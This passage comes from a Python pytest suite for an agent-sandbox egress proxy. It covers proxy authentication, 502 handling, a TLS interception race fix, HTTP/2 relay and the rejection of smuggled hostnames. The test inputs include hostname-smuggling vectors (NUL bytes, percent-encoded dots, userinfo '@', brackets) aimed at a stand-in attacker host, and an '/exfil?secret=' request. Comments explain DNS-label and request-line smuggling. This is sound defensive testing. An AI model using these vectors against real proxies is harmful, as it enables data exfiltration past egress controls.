        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()
        assert b"403 Forbidden" in response, (
            f"Expected 403 (rule mismatch) after successful auth. "
            f"A 407 here would mean the correct token was rejected "
            f"(auth check broken); a 200 would mean rule enforcement "
            f"is no longer running after auth. Got: {response[:200]!r}"
        )
    finally:
        await proxy.stop()


@pytest.mark.asyncio
async def test_s4_proxy_no_token_configured_is_back_compat(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """When the proxy is constructed WITHOUT ``auth_token`` (e.g. in
    older callers or tests that bypass the os_env wiring), the
    Proxy-Authorization check is fully off. Guards against silently
    making every existing test fail with 407.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(
        parse_rules(["GET allowed.example.com/**"]),
        cert_path,
        key_path,
    )
    port = await proxy.start_tcp()
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        writer.write(
            b"CONNECT blocked.example.com:443 HTTP/1.1\r\nHost: blocked.example.com\r\n\r\n"
        )
        await writer.drain()
        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()
        # Should hit rule enforcement directly, not 407.
        assert b"403 Forbidden" in response
        assert b"407" not in response[:32]
    finally:
        await proxy.stop()


def test_s4_strip_proxy_auth_removes_only_that_header() -> None:
    """:meth:`_strip_proxy_auth` MUST drop ``Proxy-Authorization`` so
    the token never reaches an upstream server, but MUST NOT touch
    any other header (including the cosmetically-similar
    ``Authorization`` header that legitimate apps may set).
    """
    raw = (
        b"Host: example.com\r\n"
        b"Proxy-Authorization: Basic c2VjcmV0\r\n"
        b"Authorization: Bearer real-app-token\r\n"
        b"User-Agent: ua/1.0\r\n"
        b"\r\n"
    )
    stripped = EgressProxy._strip_proxy_auth(raw)
    assert b"Proxy-Authorization" not in stripped, "Token MUST NOT survive forward"
    assert b"c2VjcmV0" not in stripped
    assert b"Authorization: Bearer real-app-token" in stripped, (
        "Stripping clobbered the application's Authorization header "
        "— the prefix match is too loose."
    )
    assert b"Host: example.com" in stripped
    assert b"User-Agent: ua/1.0" in stripped


def test_s4_check_proxy_auth_is_case_insensitive_on_header_name() -> None:
    """HTTP header field names are case-insensitive (RFC 9110 §5.1).
    Standards-compliant clients (notably ``urllib`` on some Python
    builds) emit ``proxy-authorization:`` rather than the
    title-cased form. The check MUST accept both.
    """
    # Bypass the constructor's CA-cache path machinery — we're not
    # exercising any TLS, just the static auth-header parser. The
    # cache lazily reads the paths only on cert mint.
    proxy = EgressProxy.__new__(EgressProxy)
    proxy._auth_token = "tok"
    import base64

    proxy._expected_auth_value = b"Basic " + base64.b64encode(b"omnigent:tok")

    expected = b"Basic " + base64.b64encode(b"omnigent:tok")
    lower = b"proxy-authorization: " + expected + b"\r\n\r\n"
    mixed = b"Proxy-Authorization: " + expected + b"\r\n\r\n"
    upper = b"PROXY-AUTHORIZATION: " + expected + b"\r\n\r\n"
    assert proxy._check_proxy_auth(lower) is True
    assert proxy._check_proxy_auth(mixed) is True
    assert proxy._check_proxy_auth(upper) is True


# ---------------------------------------------------------------------------
# TLS MITM protocol-swap race + silent-upstream 502
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_relay_response_returns_zero_and_none_on_clean_eof() -> None:
    """A reader at EOF returns ``(0, None)``.

    Locks in the contract callers rely on to synthesise a 502 when
    the upstream closes without sending a byte. ``bytes_written=0``
    means "empty reply"; ``exception=None`` means the reader hit a
    clean EOF rather than a transport error.
    """
    reader = asyncio.StreamReader()
    reader.feed_eof()

    # Reuse an existing event-loop reader pair as a sink — we never
    # call write because ``data`` is empty, so the writer is just a
    # passive sink. Open a localhost socket pair for a real writer.
    server_started = asyncio.Event()
    accepted: list[asyncio.StreamWriter] = []

    async def _accept(_r: asyncio.StreamReader, w: asyncio.StreamWriter) -> None:
        accepted.append(w)
        server_started.set()

    server = await asyncio.start_server(_accept, "127.0.0.1", 0)
    port = server.sockets[0].getsockname()[1]
    _, writer = await asyncio.open_connection("127.0.0.1", port)
    try:
        await asyncio.wait_for(server_started.wait(), timeout=2)
        bytes_written, exc = await EgressProxy._relay_response(reader, writer)
        assert bytes_written == 0, (
            f"Empty upstream MUST return 0 bytes (got {bytes_written}). "
            "Callers depend on this sentinel to send a 502; non-zero "
            "would silently let an empty stream reach the client."
        )
        assert exc is None, (
            f"Clean EOF MUST return None exception (got {exc!r}). "
            "A non-None here would log a misleading 'cause=...' "
            "in the 502 path."
        )
    finally:
        writer.close()
        for w in accepted:
            w.close()
        server.close()
        await server.wait_closed()


@pytest.mark.asyncio
async def test_http_empty_upstream_yields_502(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """Plain HTTP: upstream that closes without sending bytes -> 502.

    Regression guard for the dominant CI flake on this proxy's e2e
    suite — ``curl: (52) Empty reply from server`` was the most
    visible symptom. Without this branch the client would receive a
    torn TCP connection (or an empty HTTP stream) indistinguishable
    from a hard proxy block. We assert the proxy synthesises a real
    HTTP 502 with the diagnostic ``cause=EOF`` so the client sees a
    status to act on and operators see the cause in the logs.
    """
    cert_path, key_path, _ = ca_paths

    # Tiny upstream that accepts and immediately closes — simulates
    # a misbehaving server that drops the connection before writing
    # any HTTP bytes.
    async def _silent(_r: asyncio.StreamReader, w: asyncio.StreamWriter) -> None:
        w.close()

    upstream = await asyncio.start_server(_silent, "127.0.0.1", 0)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        # Rule host-match strips the port (urlparse returns hostname
        # only), so the pattern is the bare host.
        parse_rules(["GET 127.0.0.1/**"]),
        cert_path,
        key_path,
        # ``127.0.0.1`` is non-global; opt in so the destination
        # check doesn't reject before we hit the relay path under
        # test.
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", proxy_port)
        writer.write(
            f"GET http://127.0.0.1:{upstream_port}/x HTTP/1.1\r\n"
            f"Host: 127.0.0.1:{upstream_port}\r\n"
            "\r\n".encode()
        )
        await writer.drain()
        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()

        assert b"502 Bad Gateway" in response, (
            f"Silent upstream MUST surface as 502, not as a torn "
            f"connection (curl: (52) Empty reply from server) or as "
            f"empty bytes. Got: {response[:200]!r}."
        )
        # ``cause=`` is the diagnostic discriminator the proxy adds so
        # an operator can tell EOF (graceful upstream FIN) apart from
        # a transport error (TimeoutError, ConnectionResetError) in
        # the captured logs. The OS-level symptom of an
        # ``immediately-after-accept close`` varies: a graceful FIN
        # surfaces as a clean read returning ``b""`` (cause=EOF), but
        # in practice the kernel often sends a RST that the reader
        # raises as ``ConnectionResetError``. Either is correct here;
        # what matters is that the cause string is present and not
        # ``None`` — proving the 502 path is the empty-upstream
        # branch and not, say, a 502 from a failed connect.
        assert b"cause=" in response, (
            f"502 body MUST carry the diagnostic ``cause=`` label so "
            f"operators can attribute the empty reply. "
            f"Got: {response[:200]!r}."
        )
        assert b"cause=None" not in response, (
            f"``cause=None`` indicates a None exception slipped past "
            f"the tuple unpacking. Got: {response[:200]!r}."
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


@pytest.mark.asyncio
async def test_handle_connect_passes_protocol_to_start_tls_directly(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Regression guard for the TLS MITM protocol-swap race.

    The buggy pattern called ``loop.start_tls(transport,
    transport.get_protocol(), ...)`` and then swapped the protocol
    on the returned transport via ``set_protocol`` + ``connection_made``.
    Bytes that arrived between ``start_tls`` returning and the swap
    were delivered to the *original* (plaintext) protocol and lost
    to the new reader, hanging the inner ``readline()`` until its
    30 s timeout — surfacing as ``http.client.RemoteDisconnected``
    on the client.

    This test stubs ``loop.start_tls`` and asserts the protocol
    argument is a ``StreamReaderProtocol`` (i.e. our pre-created
    reader-protocol), proving we no longer pass the plaintext
    protocol and rely on a post-handshake swap. Faster and more
    deterministic than a full TLS round trip — and any future
    refactor that re-introduces the swap pattern will fail this.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET allowed.example.com/**"]), cert_path, key_path)
    port = await proxy.start_tcp()

    captured_protocols: list[object] = []

    async def _fake_start_tls(_transport, protocol, _ssl_ctx, **_kw):
        captured_protocols.append(protocol)
        raise ssl.SSLError("stubbed — short-circuit handshake")

    loop = asyncio.get_event_loop()
    # Resolve the allowed upstream to a global IP so the fail-closed
    # destination check passes and the handler reaches start_tls.
    monkeypatch.setattr(
        loop,
        "getaddrinfo",
        _stub_getaddrinfo_resolving(
            {"allowed.example.com": "93.184.216.34", "127.0.0.1": "127.0.0.1"}
        ),
    )
    monkeypatch.setattr(loop, "start_tls", _fake_start_tls)

    try:
        _, writer = await asyncio.open_connection("127.0.0.1", port)
        writer.write(
            b"CONNECT allowed.example.com:443 HTTP/1.1\r\nHost: allowed.example.com\r\n\r\n"
        )
        await writer.drain()
        # Drain the 200 Connection Established and then wait for the
        # handler to invoke start_tls — the fake raises so the handler
        # returns immediately and the connection is closed.
        with contextlib.suppress(Exception):
            await asyncio.wait_for(writer.wait_closed(), timeout=5)

        assert len(captured_protocols) == 1, (
            f"start_tls MUST be called exactly once for a CONNECT "
            f"to an allowed host (got {len(captured_protocols)} "
            f"call(s)). Setup failure?"
        )
        proto = captured_protocols[0]
        assert isinstance(proto, asyncio.StreamReaderProtocol), (
            f"start_tls MUST receive the pre-created reader-protocol, "
            f"not the plaintext protocol fetched via "
            f"``transport.get_protocol()``. Got {type(proto).__name__}. "
            f"Regression: the protocol-swap race that caused inner "
            f"GET bytes to be delivered to the wrong reader is back."
        )
    finally:
        await proxy.stop()


# ---------------------------------------------------------------------------
# S5 — parser-differential hostname canonicalization
#
# Defense against the libc/Python parser differential disclosed in
# Anthropic Claude Code's sandbox-runtime (fixed in 0.0.43). Python's
# ``str.endswith`` (used by the wildcard rule check) is byte-precise,
# while libc's ``getaddrinfo`` truncates at NUL, HTTP clients decode
# percent-encoding inconsistently, and downstream parsers handle CRLF,
# whitespace, and brackets in their own ways. Without an explicit
# canonicalization check, a host like ``attacker.example.com\x00.
# allowed.com`` (or ``%2e``-flavored, or CRLF-injected) would pass the
# ``*.allowed.com`` wildcard rule and then resolve / smuggle to the
# attacker. The proxy's own ``_assert_destination_allowed`` DNS lookup
# alone is enough to exfiltrate data via subdomain labels to the
# attacker's authoritative nameserver, even when the downstream TCP
# connect fails (``asyncio.open_connection`` rejects NULs incidentally
# via ``inet_pton``). The proxy MUST reject the host at parse time so
# DNS never fires.
# ---------------------------------------------------------------------------


def _trap_getaddrinfo(label: str) -> object:
    """Build a ``loop.getaddrinfo`` replacement that fails the test
    if invoked. Used as a tripwire to prove the host reject runs
    BEFORE ``_assert_destination_allowed`` would have done the DNS
    lookup — DNS resolution is itself the exfil channel for this
    parser-differential bug, so a reject that ALSO leaks the lookup
    is not a fix.
    """

    async def _fail(host: str, _port: int, **_kw: object) -> list[object]:
        pytest.fail(
            f"{label}: getaddrinfo called for host={host!r} — the "
            f"proxy must reject smuggled hosts BEFORE any DNS lookup, "
            f"because the lookup itself leaks data to the attacker's "
            f"nameserver via subdomain labels."
        )

    return _fail


# Each smuggled hostname pairs with the CONNECT-target form
# (``host:port``) and (where applicable) the URL form
# (``http://host/...``). Whitespace / control chars that would
# terminate the request-line token are excluded — those can't
# physically reach the proxy past ``readline().split()`` parsing;
# they're covered at the rule-layer instead.
_CONNECT_SMUGGLED_HOST_VECTORS = [
    pytest.param("attacker.example.com\x00.allowed.com", id="nul-byte"),
    pytest.param("attacker.example.com\x00", id="nul-byte-trailing"),
    pytest.param("attacker.example.com%2e.allowed.com", id="percent-encoded-dot"),
    pytest.param("attacker.example.com%00.allowed.com", id="percent-encoded-nul"),
    # ``@`` only smuggles on the CONNECT path. ``urlparse`` strips
    # userinfo from HTTP URLs, so ``http://attacker@allowed.com/``
    # legitimately resolves to ``allowed.com`` and is not a vector
    # there.
    pytest.param("attacker@allowed.com", id="userinfo-at"),
    # Brackets reach ``_handle_http`` through ``urlparse``-raising
    # rather than through the strict-allowlist check, but the
    # response is the canonical 403 either way.
    pytest.param("attacker.example.com[evil].allowed.com", id="brackets"),
]

# HTTP-path subset: ``urlparse`` filters or rejects some vectors
# before they ever reach our strict-allowlist check, so we exclude
# those from the HTTP parametrization to avoid testing ``urlparse``'s
# behavior instead of ours.
_HTTP_SMUGGLED_HOST_VECTORS = [p for p in _CONNECT_SMUGGLED_HOST_VECTORS if p.id != "userinfo-at"]


@pytest.mark.asyncio
@pytest.mark.parametrize("smuggled_host", _CONNECT_SMUGGLED_HOST_VECTORS)
async def test_s5_connect_rejects_unsafe_host_before_dns(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    smuggled_host: str,
) -> None:
    """CONNECT with a smuggled hostname is 403'd ahead of any DNS lookup,
    even when the suffix would otherwise match an allowed wildcard.
    """
    cert_path, key_path, _ = ca_paths
    rules = parse_rules(["* *.allowed.com/**"])
    proxy = EgressProxy(rules, cert_path, key_path)
    port = await proxy.start_tcp()

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _trap_getaddrinfo("CONNECT"))

    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        request = (
            f"CONNECT {smuggled_host}:443 HTTP/1.1\r\nHost: {smuggled_host}:443\r\n\r\n"
        ).encode("latin-1")
        writer.write(request)
        await writer.drain()

        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()

        assert b"403 Forbidden" in response, (
            f"CONNECT with smuggled host {smuggled_host!r} MUST be 403'd. Got: {response[:200]!r}"
        )
        # Generic body — no oracle distinguishing "invalid host" from
        # "host not allowed" for a probing attacker.
        assert b"forbidden character" in response, (
            f"403 body should identify the rejection class without "
            f"leaking a probe distinguisher. Got: {response[:200]!r}"
        )
    finally:
        await proxy.stop()


@pytest.mark.asyncio
@pytest.mark.parametrize("smuggled_host", _HTTP_SMUGGLED_HOST_VECTORS)
async def test_s5_http_rejects_unsafe_host_before_dns(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    smuggled_host: str,
) -> None:
    """Plain HTTP proxy GET with a smuggled host is 403'd ahead of
    any DNS lookup. Same parser-differential class as the CONNECT
    test above, but on the ``_handle_http`` code path.
    """
    cert_path, key_path, _ = ca_paths
    rules = parse_rules(["* *.allowed.com/**"])
    proxy = EgressProxy(rules, cert_path, key_path)
    port = await proxy.start_tcp()

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _trap_getaddrinfo("HTTP"))

    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        request = (
            f"GET http://{smuggled_host}/exfil?secret=AKIA HTTP/1.1\r\n"
            f"Host: {smuggled_host}\r\n"
            "\r\n"
        ).encode("latin-1")
        writer.write(request)
        await writer.drain()

        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()

        assert b"403 Forbidden" in response, (
            f"HTTP GET with smuggled host {smuggled_host!r} MUST be 403'd. Got: {response[:200]!r}"
        )
        assert b"forbidden character" in response, (
            f"403 body should identify the rejection class. Got: {response[:200]!r}"
        )
    finally:
        await proxy.stop()


# ---------------------------------------------------------------------------
# S6 — request-line smuggling on the CONNECT (MITM) path
#
# The CONNECT handler enforces its path/method allow-list against a
# parse of the inner (MITM-decrypted) request line, but historically
# forwarded the *raw* request-line bytes to the upstream verbatim. The
# policy parse uses ``str.split()`` (no argument), which treats bare
# ``\r``/``\t``/``\v``/``\f`` as whitespace. A sandboxed agent that
# controls the inner HTTP bytes could embed a bare ``\r`` so the proxy
# saw one (method, path) while a lenient upstream parsed a different,
# smuggled request line — collapsing a fine-grained egress rule
# (e.g. ``GET host/repos/myorg/**``) to "any method, any path" on an
# already-allow-listed host. The fix rejects control bytes in the inner
# request line AND re-serializes the forwarded request line from the
# parsed (method, path) so the policy decision and the forwarded bytes
# can never diverge.
# ---------------------------------------------------------------------------


def _resolve_to_loopback(ip: str = "127.0.0.1") -> callable:
    """Return a ``loop.getaddrinfo`` replacement resolving any host to
    *ip*, tolerant of the full ``family/type/proto/flags`` kwargs that
    ``loop.create_connection`` passes (unlike ``_stub_getaddrinfo_to``,
    which only accepts ``type``).
    """

    async def _fake(host: str, port: int, *_args: object, **_kwargs: object) -> list:
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port))]

    return _fake


def _mitm_client_send_inner(
    proxy_port: int,
    connect_target: str,
    server_hostname: str,
    ca_bundle: Path,
    inner_request: bytes,
) -> bytes:
    """Blocking helper (run via ``asyncio.to_thread``): open CONNECT to
    the proxy, complete the inner MITM TLS handshake trusting
    *ca_bundle*, send *inner_request*, and return the inner HTTP
    response bytes.
    """
    raw = socket.create_connection(("127.0.0.1", proxy_port), timeout=10)
    try:
        connect = f"CONNECT {connect_target} HTTP/1.1\r\nHost: {server_hostname}\r\n\r\n"
        raw.sendall(connect.encode("latin-1"))
        # Drain the proxy's "200 Connection Established" header block.
        established = b""
        while b"\r\n\r\n" not in established:
            chunk = raw.recv(4096)
            if not chunk:
                break
            established += chunk

        ctx = ssl.create_default_context(cafile=str(ca_bundle))
        tls = ctx.wrap_socket(raw, server_hostname=server_hostname)
        try:
            tls.sendall(inner_request)
            response = b""
            while True:
                chunk = tls.recv(4096)
                if not chunk:
                    break
                response += chunk
            return response
        finally:
            with contextlib.suppress(Exception):
                tls.close()
    finally:
        with contextlib.suppress(Exception):
            raw.close()


def _mitm_client_selected_alpn(
    proxy_port: int,
    connect_target: str,
    server_hostname: str,
    ca_bundle: Path,
) -> str | None:
    raw = socket.create_connection(("127.0.0.1", proxy_port), timeout=10)
    try:
        connect = f"CONNECT {connect_target} HTTP/1.1\r\nHost: {server_hostname}\r\n\r\n"
        raw.sendall(connect.encode("latin-1"))
        established = b""
        while b"\r\n\r\n" not in established:
            chunk = raw.recv(4096)
            if not chunk:
                break
            established += chunk

        ctx = ssl.create_default_context(cafile=str(ca_bundle))
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        ctx.set_alpn_protocols(["h2", "http/1.1"])
        tls = ctx.wrap_socket(raw, server_hostname=server_hostname)
        try:
            return tls.selected_alpn_protocol()
        finally:
            with contextlib.suppress(Exception):
                tls.close()
    finally:
        with contextlib.suppress(Exception):
            raw.close()


def test_body_transform_rebuilds_bare_lf_headers_with_one_length() -> None:
    proxy = EgressProxy.__new__(EgressProxy)
    proxy._request_body_transform = Mock(return_value=b"replacement")
    headers = b"Host: gateway.example.com\nContent-Length: 40\nTransfer-Encoding: chunked\n\n"

    forwarded, body = proxy._transform_request_body(
        "POST", "gateway.example.com", 443, "/allowed", headers, b"{}"
    )

    assert body == b"replacement"
    assert forwarded == (b"Host: gateway.example.com\r\nContent-Length: 11\r\n\r\n")
    assert b"Content-Length: 11\r\n" in proxy._force_connection_close(forwarded)


@pytest.mark.asyncio
@pytest.mark.parametrize("tls", [False, True])
async def test_compatibility_body_patch_preserves_framing_and_policy(
    ca_paths: tuple[Path, Path, Path], monkeypatch: pytest.MonkeyPatch, tls: bool
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    host = "gateway.example.com"
    received: list[tuple[bytes, bytes]] = []
    replacement = b'{"thinking":{"display":"summarized"}}'
    transform = Mock(return_value=replacement)

    async def upstream_request(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        headers = await reader.readuntil(b"\r\n\r\n")
        length = int(
            EgressProxy._parse_header_dict(headers.partition(b"\r\n")[2])["content-length"]
        )
        received.append((headers, await reader.readexactly(length)))
        writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
        await writer.drain()
        writer.close()
        await writer.wait_closed()

    upstream = await asyncio.start_server(
        upstream_request,
        "127.0.0.1",
        0,
        ssl=HostCertCache(cert_path, key_path).get_ssl_context(host) if tls else None,
    )
    upstream_port = upstream.sockets[0].getsockname()[1]
    proxy = EgressProxy(
        parse_rules([f"POST {host}/allowed"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
        request_body_transform=transform,
    )
    proxy_port = await proxy.start_tcp()
    monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", _resolve_to_loopback())
    try:
        assert not proxy._allows_http2(host)
        for path, status in (("/allowed", b"200 OK"), ("/forbidden", b"403 Forbidden")):
            target = path if tls else f"http://{host}:{upstream_port}{path}"
            request = (
                f"POST {target} HTTP/1.1\r\nHost: {host}:{upstream_port}\r\n"
                "Content-Length: 2\r\nContent-Type: application/json\r\n\r\n{}"
            ).encode()
            if tls:
                response = await asyncio.wait_for(
                    asyncio.to_thread(
                        _mitm_client_send_inner,
                        proxy_port,
                        f"{host}:{upstream_port}",
                        host,
                        bundle_path,
                        request,
                    ),
                    timeout=15,
                )
            else:
                reader, writer = await asyncio.open_connection("127.0.0.1", proxy_port)
                writer.write(request)
                await writer.drain()
                response = await asyncio.wait_for(reader.read(), timeout=5)
                writer.close()
                await writer.wait_closed()
            assert status in response
        transform.assert_called_once_with("POST", host, upstream_port, "/allowed", b"{}")
        assert len(received) == 1
        headers, body = received[0]
        assert body == replacement
        assert headers.lower().count(b"content-length:") == 1
        assert b"Content-Type: application/json" in headers
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "use_upstream_proxy,model_relay",
    [(False, False), (True, False), (False, True)],
    ids=["direct", "upstream-proxy", "model-relay"],
)
async def test_connect_relays_http2_for_unrestricted_host(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    use_upstream_proxy: bool,
    model_relay: bool,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    host = "agent.example.com"
    received_paths: list[str] = []
    connects: list[bytes] = []
    negotiated_protocols: list[str | None] = []

    async def _upstream(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        if use_upstream_proxy:
            connects.append(await reader.readuntil(b"\r\n\r\n"))
            writer.write(b"HTTP/1.1 200 Connection established\r\n\r\n")
            await writer.drain()
            await writer.start_tls(upstream_ctx)
        negotiated_protocols.append(writer.get_extra_info("ssl_object").selected_alpn_protocol())
        srv = h2.connection.H2Connection(
            config=h2.config.H2Configuration(client_side=False, header_encoding="utf-8")
        )
        srv.initiate_connection()
        writer.write(srv.data_to_send())
        await writer.drain()
        while True:
            data = await reader.read(65536)
            if not data:
                break
            for event in srv.receive_data(data):
                if isinstance(event, h2.events.RequestReceived):
                    hdrs = dict(event.headers)
                    received_paths.append(hdrs[":path"])
                    srv.send_headers(
                        event.stream_id,
                        [(":status", "200"), ("content-type", "text/plain")],
                        end_stream=False,
                    )
                    srv.send_data(event.stream_id, b"h2-ok", end_stream=True)
            out = srv.data_to_send()
            if out:
                writer.write(out)
                await writer.drain()
            if received_paths:
                break
        writer.close()

    upstream_ctx = HostCertCache(cert_path, key_path).get_ssl_context(host)
    upstream_ctx.set_alpn_protocols(["h2"])
    upstream = await asyncio.start_server(
        _upstream, "127.0.0.1", 0, ssl=None if use_upstream_proxy else upstream_ctx
    )
    upstream_port = upstream.sockets[0].getsockname()[1]
    if use_upstream_proxy:
        monkeypatch.setenv("https_proxy", f"http://127.0.0.1:{upstream_port}")
    access = ClaudeModelAccess("https://model.example.com", "x-api-key", lambda: "secret")
    factory = access.create_proxy if model_relay else EgressProxy
    proxy = factory(
        parse_rules([f"* {host}/**"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
        request_body_transform=gateway_body_transform(access.base_url) if model_relay else None,
    )
    proxy_port = await proxy.start_tcp()
    monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", _resolve_to_loopback())

    try:
        headers, body, _trailers = await asyncio.wait_for(
            asyncio.to_thread(
                _h2_client_exchange,
                proxy_port,
                f"{host}:{upstream_port}",
                host,
                bundle_path,
                [
                    (":method", "GET"),
                    (":scheme", "https"),
                    (":authority", f"{host}:{upstream_port}"),
                    (":path", "/hello"),
                ],
            ),
            timeout=15,
        )
        assert headers[":status"] == "200"
        assert body == b"h2-ok"
        assert received_paths == ["/hello"]
        assert negotiated_protocols == ["h2"]
        assert connects == (
            [
                (
                    f"CONNECT {host}:{upstream_port} HTTP/1.1\r\n"
                    f"Host: {host}:{upstream_port}\r\n\r\n"
                ).encode()
            ]
            if use_upstream_proxy
            else []
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "proxy_kind",
    ["generic", "gateway-transform", "model-relay", "unknown-transform", "missing-h2"],
)
async def test_connect_advertises_http2_only_for_safe_passthrough(
    ca_paths: tuple[Path, Path, Path],
    proxy_kind: str,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    if proxy_kind == "missing-h2":
        monkeypatch.setitem(sys.modules, "h2", None)
        monkeypatch.setitem(sys.modules, "h2.connection", None)
    cert_path, key_path, bundle_path = ca_paths
    unrestricted_host = "unrestricted.example.com"
    restricted_host = "restricted.example.com"
    credential_host = "credential.example.com"
    model_host = "model.example.com"
    access = ClaudeModelAccess(f"https://{model_host}/anthropic", "x-api-key", lambda: "secret")
    factory = access.create_proxy if proxy_kind == "model-relay" else EgressProxy
    transform: RequestBodyTransform | None = None
    if proxy_kind in ("gateway-transform", "model-relay"):
        transform = gateway_body_transform(access.base_url)
    elif proxy_kind == "unknown-transform":

        def passthrough(_method: str, _host: str, _port: int, _path: str, body: bytes) -> bytes:
            return body

        transform = passthrough
    proxy = factory(
        parse_rules(
            [
                f"* {unrestricted_host}/**",
                f"POST {restricted_host}/allowed/**",
                f"* {credential_host}/**",
                f"* {model_host}/**",
                "* 127.0.0.1/**",
            ]
        ),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
        request_body_transform=transform,
        credential_rewrites=[
            CredentialRewriteRule(
                host=credential_host,
                scheme="bearer",
                synthetic=f"{SYNTHETIC_CREDENTIAL_PREFIX}test",
                real_secret="real-secret",
            )
        ],
    )
    proxy_port = await proxy.start_tcp()

    try:
        for host, expected in (
            (unrestricted_host, "http/1.1" if proxy_kind == "unknown-transform" else "h2"),
            (restricted_host, "http/1.1" if proxy_kind == "unknown-transform" else "h2"),
            (credential_host, "http/1.1" if proxy_kind == "unknown-transform" else "h2"),
            (model_host, "h2" if proxy_kind == "generic" else "http/1.1"),
        ):
            if proxy_kind == "missing-h2":
                expected = "http/1.1"
            selected = await asyncio.wait_for(
                asyncio.to_thread(
                    _mitm_client_selected_alpn,
                    proxy_port,
                    f"{host}:443",
                    host,
                    bundle_path,
                ),
                timeout=15,
            )
            assert selected == expected, host
        if proxy_kind == "missing-h2":
            assert proxy._alpn_protocols == ["http/1.1"]
            async with await _start_capturing_upstream([]) as upstream:
                response = await _proxied_http_get(
                    proxy_port=proxy_port,
                    upstream_port=upstream.sockets[0].getsockname()[1],
                    authorization=None,
                )
                assert response.startswith(b"HTTP/1.1 200 OK")
            assert caplog.text.count("HTTP/2 unavailable because h2 isn't installed") == 1
    finally:
        await proxy.stop()


@pytest.mark.asyncio
async def test_without_h2_an_unnegotiated_http2_preface_is_refused_before_any_upstream(
    ca_paths: tuple[Path, Path, Path], monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setitem(sys.modules, "h2", None)
    monkeypatch.setitem(sys.modules, "h2.connection", None)
    cert_path, key_path, bundle_path = ca_paths
    host = "agent.example.com"
    accepted: list[bool] = []

    async def _upstream(_reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        accepted.append(True)
        writer.close()

    upstream = await asyncio.start_server(_upstream, "127.0.0.1", 0)
    upstream_port = upstream.sockets[0].getsockname()[1]
    proxy = EgressProxy(
        parse_rules([f"* {host}/**"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()
    monkeypatch.setattr(asyncio.get_event_loop(), "getaddrinfo", _resolve_to_loopback())

    try:
        # The client offers no ALPN and sends the HTTP/2 preface anyway.
        observed = await asyncio.wait_for(
            asyncio.to_thread(
                _mitm_client_send_inner,
                proxy_port,
                f"{host}:{upstream_port}",
                host,
                bundle_path,
                b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n",
            ),
            timeout=15,
        )
        assert b"403 Forbidden" in observed
        assert b"omnigent[linux-bwrap]" in observed
        assert accepted == []
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


@pytest.mark.asyncio
async def test_connect_enforces_rules_on_http2_for_path_restricted_host(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    host = "restricted.example.com"
    proxy = EgressProxy(
        parse_rules([f"POST {host}/allowed/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()

    try:
        from tests._helpers.egress_h2 import h2_client_multi_stream_exchange

        # With INITIAL_WINDOW_SIZE=0, the 403 error body must stay buffered until
        # client credit reopens, deliver complete body + END_STREAM, and leave the
        # tunnel usable for a subsequent stream.
        results = await asyncio.wait_for(
            asyncio.to_thread(
                lambda: h2_client_multi_stream_exchange(
                    proxy_port,
                    f"{host}:443",
                    host,
                    bundle_path,
                    [
                        (
                            [
                                (":method", "POST"),
                                (":scheme", "https"),
                                (":authority", host),
                                (":path", "/denied/secret"),
                            ],
                            b"",
                        ),
                        (
                            [
                                (":method", "GET"),
                                (":scheme", "https"),
                                (":authority", host),
                                (":path", "/denied/second"),
                            ],
                            b"",
                        ),
                    ],
                    sequential=True,
                    initial_window_size=0,
                    reopen_window_after_headers=True,
                )
            ),
            timeout=15,
